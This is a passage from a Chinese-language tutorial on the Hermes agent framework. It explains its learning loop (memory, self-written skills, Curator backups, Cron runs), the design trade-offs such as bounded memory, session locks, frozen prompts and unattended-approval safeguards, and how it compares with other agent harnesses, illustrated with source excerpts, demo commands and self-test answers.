第三步把一次成功对话（对比方案 A/B 线束单价、工具算出差价 12.5、给出结论）起草成技能 `weekly-report`。mini 版 `draft_skill_from_transcript` 遍历 transcript：assistant 的工具调用记成步骤，最终文本记成总结；真实工程这一步由模型在 `/learn` 提示词约束下完成，提示词把作者规范、来源卫生、知识库版式都固化进去。

```
# ── hermes-agent/agent/learn_prompt.py（第 148–172 行，文件共 209 行）
def build_learn_prompt(user_request: str) -> str:
    """Prompt for an open-ended ``/learn`` request (free text after ``/learn``);
    an empty request means "the workflow we just went through"."""
    req = (user_request or "").strip() or (
        "the workflow we just went through in this conversation — review "
        "the steps taken and distill them into a reusable skill"
    )

    return (
        "[/learn] The user wants you to learn a reusable skill from the "
        "request below, and save it.\n\n"
        f"THE REQUEST:\n{req}\n\n"
        "The request is open-ended and may mix two kinds of content, in any "
        "order: SOURCES to gather (directories, file paths, URLs, \"what we "
        "just did\", pasted notes) AND REQUIREMENTS that shape the skill "
        "(what to focus on, what to leave out, scope, naming, the angle to "
        "take). Treat EVERY part of the request as load-bearing. In "
        "particular, prose that comes after a path or link is NOT incidental "
        "— it is the user telling you what they want from that source. A "
        "request like `<url> focus on the auth flow, skip the deprecated "
        "endpoints` means: gather the URL AND honor \"focus on auth, skip "
        "deprecated\" as authoring requirements. Never fetch the first source "
        "and ignore the rest.\n\n"
        "Do this:\n"
        "1. Inventory every source the user named, using the tools you already "
```

`build_learn_prompt` 把用户请求拆成“要采集的来源（目录、URL、刚做完的事、粘贴笔记）”和“约束要求（聚焦什么、略去什么、范围、角度）”，并要求先查已有技能、能复用就 patch 扩展而不是造一个近似重复的技能。落盘前由 `skill_manage` 过 linter 与审批门（第 14、21 章讲过）；快照里 `- 技能落盘: written`，索引块为：

```
<available_skills>
- weekly-report: 周五汇总三区成本周报
</available_skills>
```

#### 3.4 Curator 先备份再巡检：旧版进 tar.gz，从不自动删除

第四步是 Curator 巡检。真实工程里 Curator 是后台编排器：闲置且距上次运行超过间隔时自动迁移生命周期（active → stale → archived），可 fork 一个辅助模型代代理 pin/归档/合并/patch 技能，且只碰 agent 自写技能。

```
# ── hermes-agent/agent/curator.py（第 210–234 行，文件共 1220 行）
def apply_automatic_transitions(now: Optional[datetime] = None) -> dict[str, int]:
    """Move every curator-managed skill between active/stale/archived based on its latest real activity; pinned skills are
    never touched. Built-ins are seeded with a baseline record on first sight so their inactivity clock starts NOW, not at epoch.
    Returns a counter dict."""
    from tools import skill_usage as _u

    now = now or datetime.now(UTC)
    stale_cutoff = now - timedelta(days=get_stale_after_days())
    archive_cutoff = now - timedelta(days=get_archive_after_days())
    # Cron-referenced skills are in use by definition (usage only bumps when a
    # job fires, so paused/rare jobs would age them out). Treat as pinned.
    protected = _cron_referenced_skills()
    counts = {"marked_stale": 0, "archived": 0, "reactivated": 0, "checked": 0, "seeded": 0}

    def _set(name: str, state: str, key: str) -> None:
        _u.set_state(name, state)
        counts[key] += 1

    from tools.skill_lock import is_locked_skill
    locked_names = _u.locked_skill_names()  # keyed by directory; rows carry the frontmatter name
    for row in _u.curated_report():
        counts["checked"] += 1
        name = row["name"]
        if row.get("pinned") or name in protected or (locked_names and is_locked_skill(name, locked_names)):
            continue
```

`apply_automatic_transitions` 按 `stale_after_days`、`archive_after_days` 两个截止时间迁移状态；pinned、被 Cron 引用、locked 的技能直接跳过；首次出现的技能先播种时间锚点而不是立刻归档。mini 版 `Curator.run` 对应这套状态机：先 `backup()` 打 tar.gz，再按年龄迁移，再做 Jaccard 相似度合并；`deleted` 字段永远为空——Curator 只归档（可恢复），从不自动删除。快照 `- 备份快照: .curator_backups/2026-01-01T00-00-01Z/skills.tar.gz`、`- 巡检结论: backup=... stale=[] archived=[] merged=[] pinned_skip=[] locked_skip=[] deleted=[]`，本轮新技能还年轻，无迁移、无归档。

#### 3.5 下周 Cron：无历史触发，索引命中技能，结果投递到平台

第五步把时间快进一周。Cron 任务存 `jobs.json`，每次触发新建一个无历史的 AIAgent，技能按名字注入，结果投递到 `job.deliver` 指定的平台。

```
# ── mini_hermes/cron.py（第 161–182 行，文件共 190 行）
    def fire(self, job: CronJob, now: float | None = None) -> CronFire:
        now = self.now() if now is None else now
        agent = self.make_agent(job=job)          # 全新 AIAgent：new instance, new session, 无历史
        status = "ok"
        try:
            output = agent.chat(job.prompt)
        except Exception as exc:
            output, status = f"{type(exc).__name__}: {exc}", "error"
        target = job.deliver
        if self.deliver_fn is not None and target != "local":
            self.deliver_fn(target, output)
        self.deliveries.append({"target": target, "text": output})
        job.last_run = now
        job.last_status = status
        job.run_count += 1
        job.next_run = next_run(job.schedule, now)
        self.store.save()
        fire = CronFire(job_id=job.id, name=job.name, fired_at=now, session_id=agent.session_id, status=status,
                        output=output, delivered_to=target, history_len=len(agent.messages),
                        iterations=agent.iteration_budget.used, next_run=job.next_run)
        self.fires.append(fire)
        return fire
```

`fire` 里 `agent = self.make_agent(job=job)` 是全新实例、新会话、无历史；`agent.chat(job.prompt)` 跑完后按 `job.deliver` 投递，更新 `last_run/last_status/run_count/next_run` 并落盘。快照 `- 触发状态: ok`、`- 全新会话历史条数: 2`（系统提示 + 本轮问答，无上周历史）、`- 投递目标: platform:chat_100`、`- 投递正文: 本周周报已生成：三区成本已汇总。`。“无历史却能复用上周经验”靠的正是前两步沉淀的记忆快照与第三步落盘的技能索引，而不是把上周聊天记录塞进上下文。

#### 3.6 最终技能/记忆快照断言项

对照快照，闭环结束时应能断言以下事实：

- MEMORY.md 含“周报口径：线束单价均为含税价，按华东/华南/华北三区汇总”，用量 28/2200，原条目在超限场景下完整保留；

- `skills/weekly-report/SKILL.md` 存在，索引块只暴露 `name + description`（渐进披露第一层），正文按需 `skill_view` 加载；

- Curator 备份目录存在 `skills.tar.gz`，本轮 `stale/archived/merged/deleted` 均为空，pinned/locked 跳过列表为空；

- Cron 任务 `weekly-report` 调度 `every:168h`，触发时 `history_len=2`，投递目标 `platform:chat_100`，正文落库可追溯；

- 会话库里上周对比会话可被 `session_search` 召回，带 snippet 与 citation，事后可回放、可导出轨迹。

### 四、动手验证

运行（在 `hermes_agent_tutorial` 目录下）：

```
python demos\run_all.py --check demo_28
```

或直接跑案例：

```
python demos\demo_28_learning_loop_capstone.py
```

应看到快照 `outputs/expected/demo_28_learning_loop_capstone.txt` 的关键行：

```
- 召回条数: 1
- 出处片段: [线束] [单价] 方案 A 方案 B 对比
- 技能落盘: written
- 备份快照: .curator_backups/2026-01-01T00-00-01Z/skills.tar.gz
- 全新会话历史条数: 2
- 投递目标: platform:chat_100
```

若 `--check` 退出码为 0，说明事件序、用量、索引块、备份路径与投递目标和快照一致；修改案例后若输出有意变化，需先核对再用 `--update` 刷新快照。

### 五、自测题与答案

1. 为什么第一步先 `session_search` 而不是直接把上周对话读进上下文？

答案：历史对话是按需召回的证据，不是常驻上下文；有界记忆只放稳定偏好，长对话细节留在会话库由 FTS5 检索补位。真实工程沿血缘回溯根会话（`tools/session_search_tool.py` 的 `_resolve_to_parent`），mini 版见 `session.py` 的 `SessionStore.search`。

2. 写记忆时如果内容超出字符上限，系统会怎样处理？

答案：拒绝本次写入并返回 `over_limit` 失败，原条目完整保留，提示先 remove/patch 或改写得更短；不会静默截断或丢弃旧条目。依据是 `mini_hermes/memory.py` 的 `_commit`/`_fail`，真实源码 `tools/memory_tool_store.py` 的 `_add_overflow`。

3. Cron 触发时新会话为什么“没有历史”却能复用上周的经验？

答案：每次 `fire` 新建无历史 AIAgent，经验来自会话开始注入的记忆快照与技能索引；技能按任务声明注入，结果再投递到平台。依据 `mini_hermes/cron.py` 的 `CronScheduler.fire`，快照 `history_len=2` 即为全新会话。

4. 面试追问：Curator 会不会把我写好的技能删了？误归档如何恢复？

答案：不会删，只迁移到归档目录（recoverable）；每次巡检前先打 tar.gz 快照，pinned/locked 与 Cron 引用技能跳过自动迁移。误归档可从 `.archive` 移回 `skills/` 并把 lifecycle 改回 active，mini 版 `Curator.restore` 即这个动作；真实工程另有 `curator_backup.py` 的快照回滚链路。

5. 学习闭环里三类产物各归谁写、生命周期谁管？

答案：MEMORY.md/USER.md 由 `memory` 工具写、受字符上限约束；SKILL.md 由模型经 `skill_manage` 起草、linter 与审批门把关、Curator 定期修剪；历史会话由会话库持久化、FTS5 检索，压缩产生血缘链。三者写入时机、容量边界与修剪责任各不相同。

## 第 29 章 Hermes 特色的代价与设计取舍

这一章是面试里最能体现深度的部分：学习闭环、长驻 Gateway、自演化技能、缓存冻结、无人值守安全、多平台适配，每一个特色都不是免费的。我们按“机制 → 收益 → 代价 → 工程出路”逐条拆，并对照案例 `demos/demo_29_tradeoffs.py` 与快照 `outputs/expected/demo_29_tradeoffs.txt`。

### 一、本章目标与前置

1. 目标 1：能对 Hermes 的六项特色各说出对应的代价、约束边界与工程缓解机制，而不是只背“它有学习闭环、有 Gateway”这类结论。

2. 目标 2：能把代价分成三类——容量代价（记忆/上下文）、一致性代价（长驻并发）、安全代价（无人值守与隔离），并说明每类靠哪一层机制兜底。

3. 目标 3：能在面试里用“先讲约束、再讲缓解”的结构回答取舍题，例如“为什么记忆要有上限”“为什么技能不能让 agent 随便写”。

前置：第 11 章（压缩与缓存）、第 12 章（有界记忆）、第 15 章（Curator 与 pin/lock）、第 19 章（执行后端）、第 21 章（审批）、第 25 章（无人值守安全）；需要先读 `mini_hermes/memory.py`、`mini_hermes/curator.py`、`mini_hermes/prompt.py`、`mini_hermes/gateway.py`、`mini_hermes/execution.py`。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| 有界记忆上限 | MEMORY.md 2200、USER.md 1375 字符左右，超限拒绝写入 | 取舍 a：容量代价 |
| 技能退化（skill decay） | 自写技能随时间过时、重叠、互相冲突或与现实冲突 | 取舍 b：修剪代价 |
| 会话级互斥锁 | 同一会话同一时刻只跑一轮，避免两条消息的历史交错 | 取舍 c：并发一致性 |
| 冻结 prompt（frozen prompt） | 一个会话只构建一次系统提示，中途不改动本轮 stable 前缀 | 取舍 d：缓存友好 |
| volatile 临时层 | 只在本次请求拼接、不写回系统提示、不落库的通知层 | 取舍 d：新知识通道 |
| 可插拔执行后端 | local/容器/SSH/无服务器等后端承担隔离，审批层只挡命令 | 取舍 e：隔离责任划分 |

### 三、真实源码逐段讲解

#### 取舍 a：有界记忆写满会丢信息 → 靠 session_search 检索补，而不是无限堆上下文

机制：记忆是两份带字符上限的 Markdown 文件，`memory` 工具只做 add/replace/patch/remove；写入前先拼候选整体算字符数，超限直接失败、原内容保留。

收益：系统提示体积可控，缓存前缀稳定；稳定偏好以短条目形式常驻每轮上下文；不会让记忆文件无限膨胀拖垮上下文窗口。

代价：写满时新信息进不来；超长条目压缩也救不回来；记忆里只留“关键事实”，过程细节必须回到历史会话里找。

工程出路：超限不静默丢数据，而是把当前条目清单回给模型，让它在一次批量 `operations` 里删旧/改短再加新条目；丢出去的细节靠 FTS5 跨会话检索补位，关键事实落历史可搜。真实源码在超限分支把实时条目带回去做整合重试：

```
# ── hermes-agent/tools/memory_tool_store.py（第 432–443 行，文件共 905 行）
    def _add_overflow(self, target: str, content: str, limit: int) -> dict[str, Any]:
        """A lone add over budget, legacy or one-item batch: the model has not consolidated yet,
        so the live entries come back (its prompt snapshot may predate other sessions' writes)."""
        entries = self._entries_for(target)
        over = len(ENTRY_DELIMITER.join(entries + [content])) - limit
        if message := _oversized_entry_message(target, entries, entries + [content], limit):
            return self._consolidation_failure(_error(message, "over_budget", usage=self._usage(target)))
        return self._failure_with_entries(target, (
            f"Memory at {self._char_count(target):,}/{limit:,} chars; adding this entry ({len(content)} chars) "
            f"would exceed the limit by {over:,} chars. Retry as ONE 'operations' batch that "
            f"removes or shortens (patch) stale entries from current_entries below to free at least "
            f"{over:,} chars AND adds this entry — the limit is checked only on the batch result."))
```

`_add_overflow` 计算“再加这条超多少字符”，若单条本身比整个 store 还长就给缩短或转技能的建议；否则要求模型用一次批量操作腾空间后再写入。失败返回里带 `failure_class: over_limit` 与当前条目清单，模型下一轮可以在同一个 `operations` 批量里先 remove/patch 旧条目、再 add 新条目，边界只在批量结果上校验一次；批量中途失败不会改 store，避免“为了腾空间先把旧条目清掉”造成中间态。

这里要分清两种“丢信息”：一种是容量写满导致的新信息进不来，出路是检索补位；另一种是条目写得过长，压缩与摘要都救不回来，出路是把流程性沉淀转成按需加载的技能，画像类事实不进技能。文档口径常把记忆工具写成 add/replace/remove 三动作，锁定源码口径还包含 `patch` 与批量 `operations`；mini 版实现了 add/replace/patch/remove 四个动作。demo_29 第一段用 30 字符小上限复现：`- 超限拒绝: {"error": "超限：写入后 32 字符 > 上限 30；…", "failure_class": "over_limit", "success": false, "usage": "9/30"}`，`- 原条目完整保留: ["周报口径：含税单价"]`，紧接着 `- 检索补位命中: True`。

#### 取舍 b：自写技能会退化 → Curator + pin/lock + 备份，而不是放任堆积

机制：agent 运行时自己起草、自己 patch 技能；后台 Curator 按活动时间戳做 active/stale/archived 迁移，合并描述高度重叠的技能；每次真实运行前先打 tar.gz 快照；pin 永不归档，lock 拒绝一切写入。

收益：流程经验沉淀成可复用产物，跨会话、跨 Cron 复用；新技能随使用情况被修剪，而不是一辈子堆在技能目录里。

代价：草稿会过时（业务口径变了）、会重叠（两个技能描述只差几个字）、会冲突（新旧口径打架）；自动修剪本身可能误判；自写技能还可能带进密钥、来路不明的指令。

工程出路：四道防线叠加。第一道是备份——巡检前快照整目录，回滚有依据：

```
# ── hermes-agent/agent/curator_backup.py（第 183–217 行，文件共 529 行）
def snapshot_skills(reason: str = "manual", *, protect_ids: Optional[set[str]] = None) -> Optional[Path]:
    """Create a tar.gz snapshot of ``~/.hermes/skills/`` and prune old ones. Returns the snapshot dir, or None when
    skipped (disabled, skills dir missing, IO error) — logged at debug so the curator never aborts a pass over a
    backup failure. ``protect_ids`` survive the prune step (rollback protects its target)."""
    if not is_enabled():
        logger.debug("Curator backup disabled by config; skipping snapshot")
        return None
    skills, backups = _skills_dir(), _backups_dir()
    if not skills.exists():
        logger.debug("No ~/.hermes/skills/ directory — nothing to back up")
        return None
    if not _mkdir(backups, "backups dir", exist_ok=True):
        return None

    base_id = _utc_id()  # Two curator runs in the same second must not clobber each other: -NN suffix.
    snap_id = next(i for i in chain([base_id], (f"{base_id}-{n:02d}" for n in count(1))) if not (backups / i).exists())
    dest = backups / snap_id
    if not _mkdir(dest, "snapshot dir", exist_ok=False):
        return None

    archive = dest / _ARCHIVE_NAME
    try:
        with tarfile.open(archive, "w:gz", compresslevel=6) as tf:
            for entry in sorted(skills.iterdir()):
                if entry.name not in _EXCLUDE_TOP_LEVEL:
                    # arcname relative to skills/ so extraction drops back in cleanly; the filter excludes nested paths too.
                    tf.add(str(entry), arcname=entry.name, recursive=True,
                           filter=lambda ti: None if _excluded_member(ti) else ti)
        # Cron capture is additive and never fails the snapshot; the manifest records whether it happened so rollback can say "no cron data".
        _write_manifest(dest, reason, archive, _count_skill_files(skills), _backup_cron_jobs_into(dest))
        _sync_snapshot(dest)
    except (OSError, tarfile.TarError) as e:
        logger.debug("Curator snapshot failed: %s", e, exc_info=True)
        shutil.rmtree(dest, ignore_errors=True)  # clean up partial snapshot
        return None
```

`snapshot_skills` 把 `skills/` 打成 tar.gz，记录文件清单与 Cron 任务备份；同秒多次运行用 `-NN` 后缀避免覆盖；快照失败只记 debug 日志、不让巡检崩掉。第二道是状态机：只碰 `source=agent` 的技能，pinned/locked/Cron 引用跳过，never delete only archive。第三道是 lock：任何 actor（`--yolo`、cron、子代理、Curator）写入都被拒。第四道是审批门与 linter：落盘前查 frontmatter、描述长度、疑似密钥。

补充一点一致性边界：Curator fork 出来的辅助模型用的是独立辅助客户端，不碰主会话的 prompt 缓存；被 Cron 引用的技能视为在用，不会因罕见触发被老化归档；bundled 与 Hub 技能不参与自动迁移。这样修剪动作既覆盖 agent 自写技能，又不会动到随安装包分发的基线能力。

demo_29 第二段：`- 备份快照存在: True`，`- 巡检迁移: ['draft-note']`（一条 2025 年初的草稿在 2026 年巡检时被标记 stale）。mini 版对应 `curator.py` 的 `backup()`、`run()` 迁移与合并、`restore()` 回滚。

#### 取舍 c：长驻进程多平台并发与状态一致性成本

机制：Gateway 是长驻进程，多个平台适配器共享同一进程；消息进来先授权、算 session key、拿会话级锁，再取/建 AIAgent 跑一轮；会话按 `platform:chat_type:chat_id[:thread]` 隔离，profile 之间目录互不可见。

收益：一个 agent 活在 Telegram、Slack、飞书、邮件等多个入口，共享人格与记忆；平台差异止于入口与展示层，核心循环复用。

代价：并发消息会交错历史；同一用户多会话、群聊与 DM、线程与主会话之间状态要分清；进程重启后内存里的 agent 实例要能恢复；多 profile 共用一个安装目录时爆炸半径要可控。

工程出路：会话键隔离 + 会话级互斥锁 + 独立会话库 + profile 目录隔离。mini 版网关主入口的锁段：

```
# ── mini_hermes/gateway.py（第 141–162 行，文件共 184 行）
        # 4) 会话级互斥锁：同一会话同时只跑一轮，避免历史交错
        lock = self.locks.setdefault(key, threading.Lock())
        if not lock.acquire(blocking=False):
            self.stats["busy"] += 1
            adapter.send(ev.chat_id, "上一条还在处理中，请稍候。")
            return GatewayReply("busy", session_key=key, reply="上一条还在处理中，请稍候。")
        try:
            agent = self.agents.get(key)
            if agent is None:
                agent = self.make_agent(session_key=key, platform=ev.platform, home=self.home)
                self.agents[key] = agent
                self.session_ids[key] = agent.session_id
            reply = agent.chat(ev.text)
            adapter.send(ev.chat_id, reply)
            for mirror in self.mirror_to:
                if mirror != ev.platform and mirror in self.platforms:
                    self.platforms[mirror].send(ev.chat_id, f"[mirrored from {ev.platform}] {reply}")
            self.stats["replied"] += 1
            return GatewayReply("reply", session_key=key, reply=reply, session_id=agent.session_id,
                                detail={"history_len": len(agent.messages)})
        finally:
            lock.release()
```

锁按 session key 取，`acquire(blocking=False)` 抢不到就回 `busy` 文案“上一条还在处理中，请稍候。”；抢到后取缓存 agent 或新建，跑完在 `finally` 释放锁。demo_29 第三段复现：先手动占住锁，第二条消息 `- 锁占用时新消息: busy`，`- busy 文案: 上一条还在处理中，请稍候。`。真实工程在 `gateway/run.py` 里还有更细的失败计数、配对状态、hook 顺序与 mirror 路由；会话状态持久化到 SQLite，进程重启后按 session key 恢复。

会话键的组成是 `agent:profile:platform:chat_type:chat_id`，有线程再追加 `:thread:<id>`；群聊与 DM、线程与主会话因此互不串历史。多 profile 场景下每个 `HERMES_HOME` 独立持有配置、记忆、会话库与 Gateway PID，爆炸半径被限制在单个 profile 目录内；子代理虽然复用同一进程，但上下文与迭代预算独立，不把父会话历史带进子回合。

#### 取舍 d：缓存友好要求 prompt 会话内冻结，与“随时注入新知识”天然冲突

机制：系统提示分 stable（身份、工具指引、技能索引）/ context（项目上下文文件）/ volatile（记忆、画像、时间戳）三层，一个会话只构建一次；记忆以会话开始时的冻结快照注入，压缩边界才重建；临时通知走 volatile 层，只在请求时拼到最后一条 user 消息上，不写回系统提示、不落库。

收益：上游前缀缓存保持温热，长驻 agent 反复回合不重复算长前缀；中途改 MEMORY.md 不会让本轮 prompt 抖动。

代价：会话中途学到的新偏好，本轮 prompt 看不到；“随时注入新知识”和“冻结稳定前缀”是直接冲突的，不能两头都占。

工程出路：区分“持久知识”与“临时通知”。持久知识改完等下一会话或压缩边界重建快照；临时信息（预算警告、上下文压力、本轮提醒）走 volatile notices，不进 stable 前缀。mini 版重建逻辑：

```
# ── mini_hermes/prompt.py（第 89–103 行，文件共 161 行）
    def rebuild_after_compaction(self, memory_store=None) -> "FrozenPrompt":
        """压缩后重建：stable/context 逐字节不变；volatile 重新取快照（真实工程在压缩边界重取）。"""
        tiers = copy.deepcopy(self.tiers)
        if memory_store is not None:
            tiers.volatile = [p for p in tiers.volatile if not p.startswith(("# MEMORY.md", "# USER.md"))]
            mem = memory_store.render_target("memory")
            usr = memory_store.render_target("user")
            if mem:
                tiers.volatile.insert(0, f"# MEMORY.md\n{mem}")
            if usr:
                tiers.volatile.insert(1, f"# USER.md\n{usr}")
        self.tiers = tiers
        self._text = tiers.render()
        self.build_count += 1
        return self
```

`rebuild_after_compaction` 深拷贝 tiers，只替换 volatile 里的 MEMORY/USER 快照，stable/context 逐字节不动。demo_29 第四段断言三条：`- 会话中写入不改变本轮 prompt: True`、`- 压缩边界重建后 volatile 刷新: True`、`- stable 字节一致: True`。真实源码对应 `agent/system_prompt.py` 文件头注释（三层结构、每会话构建一次、仅压缩触发重建）与 `agent/prompt_caching.py` 的缓存断点规划。

#### 取舍 e：无人值守时审批缺口 → write_approval + lock + allowlist + 可插拔后端

机制：无人值守有三条路径——Cron 定时触发、Gateway 平台消息、子代理委派；这三条路径上没有人可现场点“允许/拒绝”。安全边界由审批策略、技能锁、白名单/配对、可插拔执行后端共同承担。

收益：agent 可以夜间跑定时任务、跨平台回传；恶意流程在无人盯着时仍被拦住。

代价：交互模式下“弹个审批框等人确认”的做法在无人路径上失效；本地后端没有沙箱，命令一旦放行就直接落在本机；模型自写技能可能携带风险内容。

工程出路：把审批、锁定、隔离三件事拆开。审批层挡危险命令与敏感写操作；技能 lock 拒绝任何写入；`skills.write_approval` 把写入挂起待审；allowlist/DM 配对挡住陌生人；隔离交给可插拔执行后端（容器/SSH/无服务器），审批不内建在隔离层。真实 `skill_manage` 入口先过审批门与变异锁：

```
# ── hermes-agent/tools/skill_manager_tool.py（第 911–927 行，文件共 1076 行）
    # Approval gate: skills are too large to review inline, so they always stage regardless
    # of origin; bypassed when replaying an approved staged write.
    args = dict(content=content, category=category, file_path=file_path, file_content=file_content,
                old_string=old_string, new_string=new_string, replace_all=replace_all,
                absorbed_into=absorbed_into)
    if (gate_result := _apply_skill_write_gate(action, name, **args)) is not None:
        return gate_result
    if (shape_err := _op_shape_error(action, args)) is not None:
        return tool_error(shape_err, success=False)
    # Validate before the lock is keyed on the name, so a rejected name never touches .locks/
    # (create takes a bare name; the other actions also accept ``category/name``).
    if (name_err := _validate_name(name if action == "create" or not name else Path(name).name)) is not None:
        return json.dumps(_err(name_err), ensure_ascii=False)
    # A mutation is read-modify-write even when its action eventually delegates
    # to a helper: guards, ledger capture, patch matching, validation, rollback,
    # and the atomic replacement all belong to the same ownership window.
    with _skill_mutation_lock(name):
```

`_apply_skill_write_gate` 是审批门：技能体量大、不适合内联审，所以无论来源都先暂存，重放已批准的暂存写才放行；`_skill_mutation_lock` 把校验、台账捕获、patch 匹配、回滚、原子替换圈进同一所有权窗口。demo_29 第五段对比后端：`- local 后端隔离: False`、`- 容器后端隔离: True`、`- 容器只透传白名单变量: ['HERMES_ENV']`——本地后端安全完全靠审批与工具策略，容器后端承担路径/进程隔离并只透传环境白名单。

三条无人路径要分别说清：Cron 每次触发是全新无历史回合，不继承上轮上下文；Gateway 入口先过 allowlist/DM 配对，陌生人触发直接拒；子代理委派起独立上下文与预算，工具结果回填为一条工具结果。审批缺口不能靠“把 `--yolo` 关掉”一句带过，而是入口门、写入闸、执行后端三层各管一段；本地后端没有沙箱这一事实必须明确告知使用者，不能让审批层替隔离层背锅。

#### 取舍 f：多平台适配成本 → 平台差异止于入口与展示层

机制：25+ 平台适配器继承同一 base：收消息归一化成 `MessageEvent`，发消息走统一 `send`；斜杠命令、hook、mirror、回传文案在核心层统一；展示层把同一事件渲染成 CLI spinner 或聊天进度消息。

收益：新增平台只写适配器，不动循环、记忆、技能、工具；同一套人格与记忆跨入口一致。

代价：各平台消息能力不同（富文本、文件、按钮、线程），适配层要处理差异；平台侧的频控、撤回、编辑也要在适配器兜底；适配器数量本身是长期维护成本。

工程出路：核心循环只认 `MessageEvent` 与内部消息格式，平台特有能力下沉到适配器；展示差异由 `display.py` 一类渲染层处理。面试时这条可以和第 30 章对照讲：Hermes 把工程重心压在 Gateway/Cron/学习闭环，而不是编辑器集成。

#### 取舍总表（对照 demo_29 快照第六段）

| 机制 | 代价 | 缓解 |
|---|---|---|
| 有界记忆 | 写满时新信息进不来 | FTS5 跨会话检索补位，关键事实落历史可搜 |
| 技能自写 | 草稿过时、重叠、冲突 | Curator 状态机归档/合并 + pin/lock + tar.gz 备份 + 审批/linter |
| 长驻进程 | 多平台并发与状态一致性成本 | 会话键隔离 + 会话级锁 + 独立会话库 + profile 隔离 |
| 冻结 prompt | 随时注入新知识与缓存前缀冲突 | 记忆走会话快照，临时信息走 volatile/临时层 |
| 执行隔离 | 本地后端无沙箱 | 可插拔后端承担隔离，审批挡命令，环境变量白名单透传 |
| 多平台适配 | 平台能力差异与长期维护 | 统一事件抽象 + 适配器收口 + 展示层分离 |

### 四、动手验证

运行：

```
python demos\run_all.py --check demo_29
```

或直接跑案例：

```
python demos\demo_29_tradeoffs.py
```

快照 `outputs/expected/demo_29_tradeoffs.txt` 关键行：

```
- 超限拒绝: {"error": "超限：写入后 32 字符 > 上限 30；…", "failure_class": "over_limit", "success": false, "usage": "9/30"}
- 备份快照存在: True
- 锁占用时新消息: busy
- 会话中写入不改变本轮 prompt: True
- local 后端隔离: False
- 容器只透传白名单变量: ['HERMES_ENV']
```

逐条核对：超限拒绝且原条目保留、备份存在、锁占用回 busy、冻结 prompt 本轮不被新记忆改动、后端隔离责任与环境透传符合上表。

### 五、自测题与答案

1. 为什么记忆必须有字符上限，而不是让文件越长越好？

答案：记忆每轮都进系统提示，体积直接决定上下文成本与缓存前缀稳定性；有界上限迫使模型只留稳定偏好，过程细节回历史会话检索。依据 `memory.py` 的 `_commit` 校验与 `tools/memory_tool_store.py` 的 `_add_overflow`。

2. 自写技能最大的风险是什么？Hermes 用哪几层机制防退化？

答案：风险是过时、重叠、冲突以及夹带密钥/不可信指令。缓解：Curator 按活动时间迁移与合并、pin/lock 保护、tar.gz 快照可回滚、linter 查 frontmatter/密钥、审批门挂起待审。依据 `agent/curator.py`、`agent/curator_backup.py`、`tools/skill_manager_tool.py`。

3. 长驻 Gateway 如何避免两条消息的历史交错？

答案：按 session key（平台:类型:chat_id[:thread]）隔离会话，会话级互斥锁同一时刻只跑一轮，抢锁失败回 busy；会话状态持久化到 SQLite，profile 目录隔离。依据 `mini_hermes/gateway.py` 的 `handle` 与真实 `gateway/run.py`。

4. 冻结 prompt 和“会话中途记住新偏好”矛盾吗？怎么调和？

答案：本轮不矛盾——持久知识改完等下一会话或压缩边界重建快照；临时通知走 volatile 层只拼本次请求、不写回系统提示。stable 前缀逐字节不变以复用缓存。依据 `mini_hermes/prompt.py` 的 `rebuild_after_compaction` 与 `agent/system_prompt.py` 三层注释。

5. 面试追问：无人值守时审批缺口谁来补？隔离为什么不做进审批层？

答案：审批策略 + 技能 lock + write_approval 暂存 + allowlist/配对挡住入口；隔离交给可插拔执行后端（容器/SSH/无服务器），本地后端安全只靠审批与工具策略。审批层负责“挡命令”，后端负责“路径/进程/环境边界”，二者职责分开。依据 `tools/skill_manager_tool.py` 审批门与 `mini_hermes/execution.py` 的后端抽象。

## 第 30 章 与其他 Harness 的区别

这一章把 Hermes 放回 Harness 坐标系：和编码终端、研究平台、嵌入库、gateway-first 系统分别对照，落到定位、常驻形态、记忆/技能是否自演化、隔离来源、扩展机制、自动化入口六个维度。对应案例 `demos/demo_30_compare_harnesses.py`，快照 `outputs/expected/demo_30_compare_harnesses.txt`。

### 一、本章目标与前置

1. 目标 1：能用一张维度表说清 Hermes 与 OpenCode/Codex CLI、DeerFlow、DeepAgents 类系统的分野，避免面试时把“agent 框架”说成一类东西。

2. 目标 2：理解 Hermes 的差异化定位——“给学习型 agent 包一层常驻 gateway + cron + 自演化闭环”，而不是做又一个编码终端。

3. 目标 3：能解释同一任务（每周整理成本数据并跨平台推送）在不同 Harness 上的能力清单差异从哪来。

前置：第 1 章（五种入口）、第 18 章（工具注册表）、第 19 章（执行后端）、第 23 章（子代理）、第 24 章（Cron）；需要先读 `mini_hermes/loop.py`、`mini_hermes/execution.py`、`mini_hermes/cron.py`。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| 编码终端（coding CLI） | 单机回合制编码助手，终端会话结束即退出，典型如 OpenCode / Codex CLI 类 | 对照表第二列 |
| 研究平台（research orchestrator） | 图运行时串联检索/抓取/分析节点，子代理编排，典型如 DeerFlow 类 | 对照表第三列 |
| 嵌入库（embeddable library） | 被宿主应用调用的 agent 编排库，生命周期随宿主，典型如 DeepAgents 类 | 对照表第四列 |
| gateway-first | 先包一层消息网关再挂 agent 能力；与 agent-first 互为分野 | OpenClaw 类口径说明 |
| 渐进披露技能 | 索引只给名称描述，正文按需加载，再按需读 references/ | Hermes 扩展机制 |

### 三、真实源码逐段讲解

#### 3.1 六维对照总表

下表只列有据可查的定位；OpenClaw 一类 gateway-first 系统在表后单独做口径说明，不展开未核实细节。

| 维度 | Hermes（本教程内核） | OpenCode / Codex CLI 类 | DeerFlow 类 | DeepAgents 类 |
|---|---|---|---|---|
| 定位 | 长期运行、越用越懂你的通用 agent | 单机编码助手，回合制一次性任务 | 研究编排：图运行时串联检索/抓取/分析节点 | 可被宿主嵌入的 agent 编排库 |
| 常驻形态 | Gateway 长驻进程，25+ 平台适配器 | 终端会话结束即退出 | 按研究任务起图运行时 | 随宿主进程生命周期 |
| 记忆/技能是否自演化 | 有界记忆 + 自写 SKILL.md + Curator 修剪 | 以用户预置规则/片段为主，不自演化 | 以流程节点与状态为主 | 宿主提供记忆与上下文 |
| 执行隔离来源 | 可插拔后端（local/容器/SSH/无服务器） | OS 级沙箱（容器/权限降级） | 节点后端执行环境 | 由宿主环境决定 |
| 扩展机制 | 插件注册工具/hook/命令，MCP 动态接入，渐进披露技能 | 命令/工具插件 + MCP | 节点/工具注册，子代理编排 | 子代理/工具编排 |
| 自动化入口 | Cron 一等公民，定时跑完整 agent 回合 | 依赖外部调度，无内建 cron | 任务触发，无长驻平台投递 | 由宿主调用 |

